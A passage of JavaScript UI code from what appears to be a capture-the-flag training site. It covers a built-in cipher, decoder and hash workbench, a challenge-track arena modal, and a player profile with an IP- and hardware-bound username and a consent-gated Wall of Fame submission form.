        else if (op === 'gzip-enc') out = await FS_CODEC.gzipCompressB64(inp);
        else if (op === 'jwtdec') out = FS_CODEC.jwtdec(inp);
        else if (op === 'rot13') out = FS_CODEC.rot13(inp);
        else if (op === 'rot5') out = FS_CODEC.rot5(inp);
        else if (op === 'rot18') out = FS_CODEC.rot18(inp);
        else if (op === 'rot47') out = FS_CODEC.rot47(inp);
        else if (op === 'caesar') out = FS_CODEC.caesar(inp, Number(k || -3));
        else if (op === 'caesar-brute') out = FS_CODEC.caesarBrute(inp);
        else if (op === 'atbash') out = FS_CODEC.atbash(inp);
        else if (op === 'vigenere-dec') out = FS_CODEC.vigenere(inp, k, true);
        else if (op === 'vigenere-enc') out = FS_CODEC.vigenere(inp, k, false);
        else if (op === 'beaufort') out = FS_CODEC.beaufort(inp, k);
        else if (op === 'affine-dec') out = FS_CODEC.affine(inp, k || '5,8', true);
        else if (op === 'affine-enc') out = FS_CODEC.affine(inp, k || '5,8', false);
        else if (op === 'railfence-dec') out = FS_CODEC.railFenceDec(inp, k || '3');
        else if (op === 'railfence-enc') out = FS_CODEC.railFenceEnc(inp, k || '3');
        else if (op === 'bacon-dec') out = FS_CODEC.baconDec(inp);
        else if (op === 'bacon-enc') out = FS_CODEC.baconEnc(inp);
        else if (op === 'polybius-dec') out = FS_CODEC.polybiusDec(inp);
        else if (op === 'polybius-enc') out = FS_CODEC.polybiusEnc(inp);
        else if (op === 'a1z26-dec') out = FS_CODEC.a1z26Dec(inp);
        else if (op === 'a1z26-enc') out = FS_CODEC.a1z26Enc(inp);
        else if (op === 'morse-dec') out = FS_CODEC.morseDec(inp);
        else if (op === 'morse-enc') out = FS_CODEC.morseEnc(inp);
        else if (op === 'rev') out = FS_CODEC.rev(inp);
        else if (op === 'xor') {
          const r = FS_CODEC.xorDecrypt(k || '0x2A', inp);
          out = `TEXT: ${r.text}\nHEX : ${r.hex}`;
        } else if (op === 'xor-brute') {
          out = FS_CODEC.xorBrute(inp);
        } else if (op === 'rc4') {
          const r = FS_CODEC.rc4(k, inp);
          out = `TEXT: ${r.text}\nHEX : ${r.hex}`;
        } else if (op === 'aes-enc') {
          if (!k) throw new Error('Enter passphrase in Key field.');
          out = await FS_CODEC.aesEnc(k, inp);
        } else if (op === 'aes-dec') {
          if (!k) throw new Error('Enter passphrase in Key field.');
          out = await FS_CODEC.aesDec(k, inp);
        } else if (op === 'aes-cbc-enc') {
          if (!k) throw new Error('Enter passphrase in Key field.');
          out = await FS_CODEC.aesCbcEnc(k, inp);
        } else if (op === 'aes-cbc-dec') {
          if (!k) throw new Error('Enter passphrase in Key field.');
          out = await FS_CODEC.aesCbcDec(k, inp);
        } else if (op === 'cisco7') {
          out = FS_CODEC.cisco7Dec(inp);
        } else if (op === 'hash') {
          const h = await FS_CODEC.hashAll(inp);
          out = `SHA-256 : ${h.sha256}\nSHA-384 : ${h.sha384}\nSHA-512 : ${h.sha512}\nSHA-1   : ${h.sha1}\nMD5     : ${h.md5}\nCRC32   : ${h.crc32}\nAdler32 : ${h.adler32}\nFNV-1a  : ${h.fnv1a}`;
        } else if (op === 'hmac') {
          if (!k) throw new Error('Enter secret key in Key field.');
          const sig = await FS_CODEC.hmacSha256(k, inp);
          out = `HMAC-SHA256: ${sig}\nFIRST 8 HEX: ${sig.slice(0, 8)}`;
        } else if (op === 'hmac512') {
          if (!k) throw new Error('Enter secret key in Key field.');
          const sig = await FS_CODEC.hmacSha512(k, inp);
          out = `HMAC-SHA512: ${sig}`;
        } else if (op === 'bip39') {
          out = await FS_CODEC.bip39Inspect(inp, k);
        } else if (op === 'dbparse') {
          out = FS_CODEC.dbDsnParse(inp);
        } else if (op === 'serial') {
          out = FS_CODEC.serialInspect(inp);
        } else if (op === 'iocs') {
          out = FS_CODEC.extractIocs(inp);
        } else if (op === 'entropy') {
          const e = FS_CODEC.shannonEntropy(inp);
          out = `SHANNON ENTROPY: ${e.toFixed(4)} bits/char\nINPUT LENGTH   : ${inp.length} chars\nINTERPRETATION : ${e > 5.8 ? 'High randomness — likely Encrypted, Compressed, or Random Key/Hash' : (e > 4.2 ? 'Medium — likely Base64 / Hex / Code / Structured Token' : 'Low — likely Plaintext / Classical Cipher / Repeating Data')}`;
        }
        codecOutArea.value = out;
        playHudSfx('tty-exec');
      } catch (err) {
        codecOutArea.value = `[ERROR] ${err?.message || 'Operation failed — verify input format & key.'}`;
        playHudSfx('tty-deny');
      }
    }
    const ctfCodecPopEl = SEC.el('div', { className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': 'Built-In Offline Crypto, Encoder, Decoder, Encryptor and Decryptor Lab' }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        SEC.el('span', { text: '🔐 BUILT-IN OFFLINE CODEC & CRYPTO LAB // 55+ ENCODERS, DECODERS, CIPHERS, HASH & FORENSIC ANALYZERS' }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
          text: 'CLOSE ×',
          onClick: () => ctfCodecPopEl.classList.add('is-hidden')
        })
      ]),
      SEC.el('div', { className: 'cmd-codec-wrap' }, [
        SEC.el('div', { className: 'cmd-codec-controls' }, [
          codecOpSel,
          codecKeyIn,
          SEC.el('button', { type: 'button', className: 'cmd-ctf-dock-btn is-on', text: '⚡ RUN', onClick: () => runCodecWorkbench() }),
          SEC.el('button', { type: 'button', className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent', text: '✨ AUTO-DECODE', onClick: () => { codecOpSel.value = 'autodecode'; runCodecWorkbench('autodecode'); } }),
          SEC.el('button', { type: 'button', className: 'cmd-ctf-dock-btn', text: '⇄ SWAP', onClick: () => { if (codecOutArea.value) { codecInArea.value = codecOutArea.value; codecOutArea.value = ''; } } }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn',
            text: '📋 COPY',
            onClick: () => {
              if (codecOutArea.value && navigator.clipboard) {
                navigator.clipboard.writeText(codecOutArea.value).then(() => showToast('📋 Codec output copied!')).catch(() => {});
              }
            }
          })
        ]),
        SEC.el('div', { className: 'cmd-codec-grid' }, [
          SEC.el('div', { className: 'cmd-codec-box' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'INPUT PAYLOAD / CIPHERTEXT / HASH / SEED / DSN' }),
            codecInArea
          ]),
          SEC.el('div', { className: 'cmd-codec-box' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'OUTPUT RESULT (100% OFFLINE — ZERO EXTERNAL SERVERS)' }),
            codecOutArea
          ])
        ]),
        SEC.el('div', { className: 'cmd-codec-pill-row' }, [
          ['rot13', 'ROT13'], ['rot47', 'ROT47'], ['caesar-brute', 'Caesar Brute 25'], ['atbash', 'Atbash'],
          ['vigenere-dec', 'Vigenere Dec'], ['b64dec', 'Base64 Dec'], ['b32dec', 'Base32 Dec'], ['b58dec', 'Base58 Dec'],
          ['b85dec', 'Base85 Dec'], ['hex2txt', 'Hex -> Txt'], ['bin2txt', 'Bin -> Txt'], ['urldec', 'URL Dec'],
          ['gzip-dec', 'Gzip Dec'], ['xor-brute', 'XOR Brute 256'], ['rc4', 'RC4'], ['aes-dec', 'AES-256-GCM Dec'],
          ['cisco7', 'Cisco-7 Dec'], ['jwtdec', 'JWT Inspect'], ['hashid', 'Hash ID'], ['hash-verify', 'Hash Verify'],
          ['hash', 'SHA/MD5/CRC'], ['hmac', 'HMAC-256'], ['bip39', 'BIP-39 Seed'], ['dbparse', 'DB DSN'],
          ['serial', 'Serial/UUID'], ['iocs', 'Extract IOCs'], ['entropy', 'Entropy']
        ].map(([opId, lbl]) => SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-chip-btn',
          text: lbl,
          onClick: () => { codecOpSel.value = opId; runCodecWorkbench(opId); }
        })))
      ])
    ]);

    function openCtfCodecModal() {
      ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
      ctfExplorerPopEl.classList.add('is-hidden');
      ctfProfilePopEl.classList.add('is-hidden');
      ctfLeaderboardPopEl.classList.add('is-hidden');
      if (typeof ctfProArenaPopEl !== 'undefined' && ctfProArenaPopEl) ctfProArenaPopEl.classList.add('is-hidden');
      ctfCodecPopEl.classList.remove('is-hidden');
      codecInArea.focus();
    }

    // ==================== SEPARATED PRO COMPETITION ARENA POP-OUT MODAL (80 SERIOUS CHALLENGES • 8 TRACKS) ====================
    let proTrackFilter = 'all';
    const ctfProArenaBodyEl = SEC.el('div', { className: 'cmd-ctf-dash-body' });
    const ctfProArenaTitleEl = SEC.el('span', { text: `🏆 SEPARATED PRO COMPETITION ARENA // ${PRO_CHALLENGES.length} SERIOUS CHALLENGES • 8 SPECIALIZED TRACKS` });
    const ctfProArenaPopEl = SEC.el('div', { id: 'cmd-pro-arena-pop', className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': 'Separated 8-Track Pro Competition Arena' }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        ctfProArenaTitleEl,
        SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
          text: 'CLOSE ×',
          onClick: () => ctfProArenaPopEl.classList.add('is-hidden')
        })
      ]),
      ctfProArenaBodyEl
    ]);

    function renderProArenaModal() {
      ctfProArenaBodyEl.textContent = '';
      const done = new Set(proArenaState.solvedIds);
      const totalP = PRO_CHALLENGES.length || 80;
      const totalPXp = PRO_ARENA_DATA.totalXp || 32950;
      ctfProArenaTitleEl.textContent = `🏆 SEPARATED PRO COMPETITION ARENA // ${proArenaState.solvedIds.length}/${totalP} SOLVED • ${proArenaState.xp.toLocaleString()}/${totalPXp.toLocaleString()} PRO XP`;

      ctfProArenaBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-box' }, [
        SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: '8 SPECIALIZED SERIOUS COMPETITION DISCIPLINES (COMPLETELY SEPARATED FROM THE 300-MISSION CORE ARENA)' }),
        SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Reverse Engineering • Binary Analysis • Malware Analysis (Static) • Digital Forensics • Cryptography • Offensive Security (Authorized Lab) • OSINT • Creative & Analytical Problem Solving. Zero Googleable trivia — every flag requires live lab inspection & mathematical reasoning!' })
      ]));

      const trackPills = [
        SEC.el('button', {
          type: 'button',
          className: `cmd-ctf-dock-btn${proTrackFilter === 'all' ? ' is-on' : ''}`,
          text: `ALL 8 TRACKS (${totalP})`,
          onClick: () => { proTrackFilter = 'all'; renderProArenaModal(); }
        }),
        ...PRO_TRACKS.map((t) => {
          const solvedCnt = PRO_CHALLENGES.filter((c) => c.trackKey === t.key && done.has(c.id)).length;
          return SEC.el('button', {
            type: 'button',
            className: `cmd-ctf-dock-btn${proTrackFilter === t.key ? ' is-on' : ''}`,
            text: `${t.label} (${solvedCnt}/${t.count})`,
            onClick: () => { proTrackFilter = t.key; renderProArenaModal(); }
          });
        })
      ];
      ctfProArenaBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-dock-group' }, trackPills));

      // Quick 7-Tool Analysis Strip
      ctfProArenaBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
        SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'LAB TOOLS:' }),
        ...[
          ['readelf-lab', 'readelf-lab'],
          ['malware-lab', 'malware-lab'],
          ['mem-inspect', 'mem-inspect'],
          ['crypto-lab', 'crypto-lab'],
          ['lab-audit', 'lab-audit'],
          ['osint-pivot', 'osint-pivot'],
          ['logic-lab', 'logic-lab']
        ].map(([cmdTxt, lbl]) => SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-chip-btn',
          text: lbl,
          onClick: () => { ctfProArenaPopEl.classList.add('is-hidden'); runFromHudChip(cmdTxt); }
        }))
      ]));

      const filtered = PRO_CHALLENGES.filter((c) => proTrackFilter === 'all' || c.trackKey === proTrackFilter);
      ctfProArenaBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-solved-grid' }, filtered.map((ch) => {
        const isSolved = done.has(ch.id);
        return SEC.el('article', { className: `cmd-ctf-solved-card${isSolved ? ' is-solved' : ''}` }, [
          SEC.el('div', { className: 'cmd-ctf-solved-card__head' }, [
            SEC.el('span', { text: `${isSolved ? '✓' : '▸'} ${ch.id} [${ch.trackShort} • ${ch.difficulty}]` }),
            SEC.el('span', { text: `+${ch.xp} XP` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-solved-card__title', text: ch.title }),
          SEC.el('div', { className: 'cmd-ctf-solved-card__meta', text: ch.prompt }),
          SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
            SEC.el('button', {
              type: 'button',
              className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
              text: isSolved ? '✓ REVIEW IN TTY0' : '▶ LAUNCH IN TTY0',
              onClick: () => { ctfProArenaPopEl.classList.add('is-hidden'); runFromHudChip(`pro hop ${ch.num}`); }
            }),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-ctf-chip-btn',
              text: `⚡ ${ch.toolCmd.slice(0, 26)}`,
              onClick: () => { ctfProArenaPopEl.classList.add('is-hidden'); runFromHudChip(ch.toolCmd); }
            })
          ])
        ]);
      })));
    }

    function openProArenaModal() {
      ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
      ctfExplorerPopEl.classList.add('is-hidden');
      ctfProfilePopEl.classList.add('is-hidden');
      ctfLeaderboardPopEl.classList.add('is-hidden');
      if (ctfCodecPopEl) ctfCodecPopEl.classList.add('is-hidden');
      renderProArenaModal();
      ctfProArenaPopEl.classList.remove('is-hidden');
    }

    // ==================== PERSONAL CHALLENGER PROFILE & FINISHED QUESTS DASHBOARD ====================
    let profTierFilter = 'all';
    let profDomainFilter = 'all';
    let profSortBy = 'newest';
    const ctfProfileBodyEl = SEC.el('div', { className: 'cmd-ctf-dash-body' });
    const ctfProfilePopEl = SEC.el('div', { className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': 'My Challenger Profile & Finished Challenges Dashboard' }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        SEC.el('span', { text: '👤 MY CHALLENGER PROFILE & FINISHED QUESTS DASHBOARD // TRACK SKILLS OBTAINED' }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
          text: 'CLOSE ×',
          onClick: () => ctfProfilePopEl.classList.add('is-hidden')
        })
      ]),
      ctfProfileBodyEl
    ]);

    function renderCtfProfileModal() {
      ctfProfileBodyEl.textContent = '';
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const solvedList = CTF_QUEST_CHAIN.filter((q) => solvedSet.has(q.id));
      const curRankDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
      const xpPct = Math.min(100, Math.round((ctfQuestState.xp / Math.max(1, CTF_TOTAL_XP_POOL)) * 100));
      const ipDisplay = vAnonState.active
        ? `${vAnonState.maskedIp} [ANON SHIELD]`
        : (ctfVisitorNet.ip || 'Resolving...');
      const locDisplay = vAnonState.active
        ? `${vAnonState.city}, ${vAnonState.country}`
        : `${ctfVisitorNet.loc || 'Global Node'}${ctfVisitorNet.isp ? ` • ${ctfVisitorNet.isp}` : ''}`;

      // Editable Callsign + Live Sync to Global Ranks
      const csInput = SEC.el('input', {
        type: 'text',
        className: 'cmd-ctf-input',
        value: ctfQuestState.callsign || '',
        maxlength: '28',
        placeholder: 'Set your Operator Callsign / Handle...'
      });
      const csSaveBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-dock-btn is-on',
        text: '💾 SAVE UNIQUE NAME & SYNC',
        onClick: async () => {
          const cleanName = csInput.value.replace(/[^a-zA-Z0-9 _.-]/g, '').trim().slice(0, 28);
          if (!cleanName || cleanName.length < 2) { showToast('⚠ Enter at least 2 characters for your unique profile name.'); return; }
          const prevName = ctfQuestState.callsign;
          ctfQuestState.callsign = cleanName;
          const res = await syncCtfLeaderboardProfile();
          if (res && res.ok === false) {
            if (res.code === 'NAME_ALREADY_EXISTS') ctfQuestState.callsign = prevName;
            saveCtfQuestState();
            showToast(res.error || '⚠ Profile name or IP lock rejected this change.');
            renderCtfProfileModal();
            return;
          }
          saveCtfQuestState();
          showToast(`✅ Unique Operator Name locked & synced: ${ctfQuestState.callsign}`);
          renderCtfProfileModal();
        }
      });

      if (!isTerminalUserVerifiedForWof()) {
        ctfProfileBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-box' }, [
          SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: '🔒 WALL OF FAME ADMISSION SEALED — TERMINAL USER ACCESS REQUIRED' }),
          SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Unauthenticated guests are NOT added to the Public Wall of Fame or Challengers Bulletin. Crack the TerminalDeck personal user login challenge inside TTY0 (binding your own live IP endpoint or personal handle) to unlock live public ranking!' })
        ]));
      }
      if (ctfIdentityLockAlert) {
        const alertChildren = [
          SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: `🔒 1-IP • HARDWARE MACHINE ID • UNIQUE NAME RULE (${ctfIdentityLockAlert.code})` }),
          SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: ctfIdentityLockAlert.error })
        ];
        if (ctfIdentityLockAlert.boundProfile) {
          alertChildren.push(SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: `🔗 RESUME BOUND PROFILE: ${ctfIdentityLockAlert.boundProfile.callsign}`,
            onClick: () => {
              bindToExistingServerProfile(ctfIdentityLockAlert.boundProfile);
              showToast(`Resumed bound profile: ${ctfQuestState.callsign}`);
              renderCtfProfileModal();
            }
          }));
        }
        ctfProfileBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-box' }, alertChildren));
      }

      ctfProfileBodyEl.appendChild(
        SEC.el('div', { className: 'cmd-ctf-prof-grid' }, [
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'UNIQUE OPERATOR NAME (1 NAME • 1 IP • 1 HWID)' }),
            SEC.el('div', { className: 'cmd-ctf-callsign-row' }, [csInput, csSaveBtn]),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: `🔒 Lock Status: ${ctfQuestState.ipLockStatus === 'VERIFIED_ISP_SWITCH' ? 'VERIFIED ISP SWITCH' : '1-IP & HARDWARE ID BOUND'} (${ctfQuestState.hwidTag || (cachedHardwareMachineId ? cachedHardwareMachineId.slice(0, 9) : 'HW-VERIFIED')})` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'YOUR REAL NODE & NETWORK INFO' }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__v', text: ipDisplay }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: `${locDisplay} • ${getVisitorDeviceLabel()}` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'CAREER RANK & FINISHED PROGRESS' }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__v', text: curRankDef.title }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: `${solvedList.length}/${CTF_QUEST_CHAIN.length} Finished (${xpPct}%) • ${ctfQuestState.xp.toLocaleString()} / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP` })
          ])
        ])
      );

      // Skills Obtained Matrix
      const domainCounts = new Map();
      solvedList.forEach((q) => domainCounts.set(q.domain, (domainCounts.get(q.domain) || 0) + 1));
      const skillsCard = SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
        SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: `CYBERSECURITY SKILLS OBTAINED (${domainCounts.size} DOMAINS MASTERED)` })
      ]);
      if (domainCounts.size) {
        skillsCard.appendChild(
          SEC.el('div', { className: 'cmd-ctf-skill-row' }, [...domainCounts.entries()].sort((a, b) => b[1] - a[1]).map(([dom, cnt]) =>
            SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `✓ ${dom} (${cnt})` })
          ))
        );
      } else {
        skillsCard.appendChild(SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Solve your first challenge ("hop 1" or "quests") to unlock verified defensive skill badges here!' }));
      }
      ctfProfileBodyEl.appendChild(skillsCard);

      // Official Wall of Fame / Hall of Fame Profile Submission Box
      // Open to ALL Authenticated Terminal Users (synced directly to FS-VAULT Studio & Public Bulletin at ANY rank/points; unlocks "login users <your-username>" on this locked IP+HWID!)
      const isTermAuthed = isTerminalUserVerifiedForWof();
      const isWofGm = solvedList.length >= CTF_QUEST_CHAIN.length || ctfQuestState.rank >= 9;
      const wofRemaining = Math.max(0, CTF_QUEST_CHAIN.length - solvedList.length);
      const wofBox = SEC.el('div', { className: 'cmd-ctf-wof-box' }, [
        SEC.el('div', { className: 'cmd-ctf-wof-box__head' }, [
          SEC.el('span', { text: isWofGm ? `🏆 OFFICIAL WALL OF FAME — VERIFIED ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} GRANDMASTER PROFILE` : '🏆 SUBMIT PROFILE TO WALL OF FAME & REGISTER YOUR IP-LOCKED USERNAME' }),
          SEC.el('span', { className: 'cmd-ctf-skill-pill', text: ctfQuestState.wallOfFameSubmitted ? '🏆 GRANDMASTER PUBLISHED' : (ctfQuestState.profileSubmitted ? '✓ PROFILE SYNCED & USERNAME BOUND' : `${solvedList.length}/${CTF_QUEST_CHAIN.length} SOLVED`) })
        ])
      ]);
      if (!isTermAuthed) {
        const wofBar = SEC.el('div', { className: 'cmd-ctf-xp-fill' });
        wofBar.style.width = `${xpPct}%`;
        wofBox.appendChild(SEC.el('div', { className: 'cmd-ctf-xp-track' }, [wofBar]));
        wofBox.appendChild(SEC.el('span', {
          className: 'cmd-ctf-prof-card__sub',
          text: '🔒 Crack the TerminalDeck personal IP login inside TTY0 first to unlock Hall of Fame profile submission and bind your unique IP-locked username!'
        }));
      } else {
        const wofNameIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-ctf-input',
          value: /^defender-[a-z0-9]{3,6}$/i.test(ctfQuestState.callsign || '') ? '' : (ctfQuestState.callsign || ''),
          maxlength: '28',
          placeholder: 'Unique Username / Name * (becomes your IP-locked login!)'
        });
        const wofEmailIn = SEC.el('input', {
          type: 'email',
          className: 'cmd-ctf-input',
          value: ctfQuestState.email || '',
          maxlength: '120',
          required: 'required',
          placeholder: 'Valid Email Address * (Required — Private to Admin Vault, NEVER public!)'
        });
        const wofRoleIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-ctf-input',
          value: ctfQuestState.roleTitle || '',
          maxlength: '64',
          placeholder: 'Role / Specialty (e.g. SOC Analyst, DFIR Lead, White Hat)'
        });
        const wofUrlIn = SEC.el('input', {
          type: 'url',
          className: 'cmd-ctf-input',
          value: ctfQuestState.socialUrl || '',
          maxlength: '180',
          placeholder: 'Optional Public Profile URL (https://github.com/... or https://x.com/...)'
        });
        const wofBioIn = SEC.el('textarea', {
          className: 'cmd-ctf-wof-textarea cmd-ctf-wof-form__full',
          maxlength: '260',
          placeholder: 'Write your cybersecurity defender biography & skills obtained to inspire fellow challengers...'
        });
        wofBioIn.value = ctfQuestState.bio || '';
        const wofConsentCb = SEC.el('input', { type: 'checkbox', checked: Boolean(ctfQuestState.profileSubmitted || ctfQuestState.wallOfFameSubmitted) });
        const wofStatusEl = SEC.el('span', {
          className: 'cmd-ctf-prof-card__sub',
          text: ctfQuestState.profileSubmitted
            ? `✅ Profile synced! Verified email recorded privately in Admin Vault. Log in on this locked IP + Hardware ID via "login users ${ctfQuestState.callsign}". ${isWofGm ? 'Tier 1 Grandmaster badge active!' : `${wofRemaining} quests left to earn Tier 1 Grandmaster!`}`
            : 'Provide your unique username & valid email address (stored privately in Admin Vault — NEVER shown publicly!) to join the Official Wall of Fame Bulletin & lock your username to your IP + Hardware Machine ID.'
        });
        const wofSubmitBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
          text: ctfQuestState.profileSubmitted ? '↻ UPDATE HALL OF FAME PROFILE' : '🏆 SUBMIT TO WALL OF FAME & LOCK USERNAME',
          onClick: async () => {
            const cleanName = wofNameIn.value.replace(/[^a-zA-Z0-9 _.-]/g, '').trim().slice(0, 28);
            const cleanEmail = wofEmailIn.value.trim().toLowerCase().slice(0, 120);
            if (!cleanName || cleanName.length < 2 || /^defender-[a-z0-9]{3,6}$/i.test(cleanName)) {
              wofStatusEl.textContent = '⚠ Enter a unique personal username/name (at least 2 characters, not default Defender-XXXX).';
              return;
            }
            if (!/^[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,12}$/i.test(cleanEmail)) {
              wofStatusEl.textContent = '📧 Please enter a valid email address (required to register your Challenger Profile — kept strictly private in Admin Vault).';
              wofEmailIn.focus();
              return;
            }
            if (!wofConsentCb.checked) { wofStatusEl.textContent = '⚠ Please check the public Wall of Fame listing consent box first.'; return; }
            const cleanUrl = wofUrlIn.value.trim();
            if (cleanUrl && !/^https:\/\//i.test(cleanUrl)) { wofStatusEl.textContent = '⚠ Profile link must start with https://'; return; }
            const prevName = ctfQuestState.callsign;
            ctfQuestState.callsign = cleanName;
            ctfQuestState.email = cleanEmail;
            ctfQuestState.roleTitle = wofRoleIn.value.trim().slice(0, 64);
            ctfQuestState.bio = wofBioIn.value.trim().slice(0, 260);
            ctfQuestState.socialUrl = cleanUrl.slice(0, 180);
            wofSubmitBtn.disabled = true;
            wofStatusEl.textContent = 'Verifying Email, 1-IP + Hardware ID Lock, Unique Name & syncing to Wall of Fame...';
            const res = await syncCtfLeaderboardProfile({
              submitProfile: true,
              submitWallOfFame: isWofGm,
              email: cleanEmail,
              roleTitle: ctfQuestState.roleTitle,
              bio: ctfQuestState.bio,
              socialUrl: ctfQuestState.socialUrl
            });
            wofSubmitBtn.disabled = false;
            if (res && res.ok && res.entry) {
              ctfQuestState.profileSubmitted = true;
              if (res.entry.wallOfFameSubmitted) ctfQuestState.wallOfFameSubmitted = true;
              saveCtfQuestState();
              wofStatusEl.textContent = `✅ SYNCED & VERIFIED! "${cleanName}" is live on the Wall of Fame Bulletin (Email & IP stored privately in Admin Vault — NEVER exposed publicly)!`;
              showToast(`🏆 "${cleanName}" synced to Wall of Fame & IP-locked!`);
              playHudSfx('unlock');
              renderCtfProfileModal();
            } else if (res && res.error) {
              if (res.code === 'NAME_ALREADY_EXISTS') ctfQuestState.callsign = prevName;
              saveCtfQuestState();
              wofStatusEl.textContent = res.error;
              showToast(res.error);
            } else {
              saveCtfQuestState();
              wofStatusEl.textContent = '⚠ Could not reach live Wall of Fame API right now — try again when online.';
            }
          }
        });
        wofBox.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-form' }, [wofNameIn, wofEmailIn, wofRoleIn, wofUrlIn, wofBioIn]));
        wofBox.appendChild(SEC.el('label', { className: 'cmd-ctf-wof-consent' }, [
          wofConsentCb,
          SEC.el('span', { text: 'I consent to publicly publish my Unique Name, Role, Biography, Rank, Finished Quests, Skills & Time Spent on the Wall of Fame Bulletin (my email address & real IP are sent privately to the Admin Vault and are NEVER leaked publicly).' })
        ]));
        wofBox.appendChild(SEC.el('div', { className: 'cmd-ctf-dock-group' }, [wofSubmitBtn, wofStatusEl]));
      }
      ctfProfileBodyEl.appendChild(wofBox);

      // Categorize & Sort Controls for Finished Quests
      const domainsList = ['all', ...new Set(solvedList.map((q) => q.domain))];
      const domSelect = SEC.el('select', {
        className: 'cmd-ctf-select',
        'aria-label': 'Filter finished quests by skill domain',
        onChange: (e) => { profDomainFilter = e.target.value; renderCtfProfileModal(); }
      }, domainsList.map((d) => {
        const opt = SEC.el('option', { value: d, text: d === 'all' ? 'All Skill Categories' : d });
        if (d === profDomainFilter) opt.selected = true;
        return opt;
      }));
      const sortSelect = SEC.el('select', {
        className: 'cmd-ctf-select',
        'aria-label': 'Sort finished quests',
        onChange: (e) => { profSortBy = e.target.value; renderCtfProfileModal(); }
      }, [
        ['newest', 'Sort: Newest Finished'],
        ['xp', 'Sort: Highest XP'],
        ['num', 'Sort: Quest Number (#)'],
        ['domain', 'Sort: Category / Domain']
      ].map(([val, lbl]) => {
        const opt = SEC.el('option', { value: val, text: lbl });
        if (val === profSortBy) opt.selected = true;
        return opt;
      }));

      const tierRow = SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
        ...['all', 'easy', 'normal', 'hard', 'elite'].map((tk) => SEC.el('button', {
          type: 'button',
          className: `cmd-ctf-dock-btn${profTierFilter === tk ? ' is-on' : ''}`,
          text: tk === 'all' ? `ALL FINISHED (${solvedList.length})` : tk.toUpperCase(),
          onClick: () => { profTierFilter = tk; renderCtfProfileModal(); }
        })),
        domSelect,
        sortSelect
      ]);
      ctfProfileBodyEl.appendChild(tierRow);

      let filteredSolved = solvedList.filter((q) =>
        (profTierFilter === 'all' || q.tier === profTierFilter) &&
        (profDomainFilter === 'all' || q.domain === profDomainFilter)
      );
      filteredSolved = filteredSolved.slice().sort((a, b) => {
        if (profSortBy === 'xp') return (b.xp - a.xp) || (a.num - b.num);
        if (profSortBy === 'num') return a.num - b.num;
        if (profSortBy === 'domain') return a.domain.localeCompare(b.domain) || (a.num - b.num);
        const ta = String((ctfQuestState.solvedMeta && ctfQuestState.solvedMeta[a.id] && ctfQuestState.solvedMeta[a.id].ts) || '');
        const tb = String((ctfQuestState.solvedMeta && ctfQuestState.solvedMeta[b.id] && ctfQuestState.solvedMeta[b.id].ts) || '');
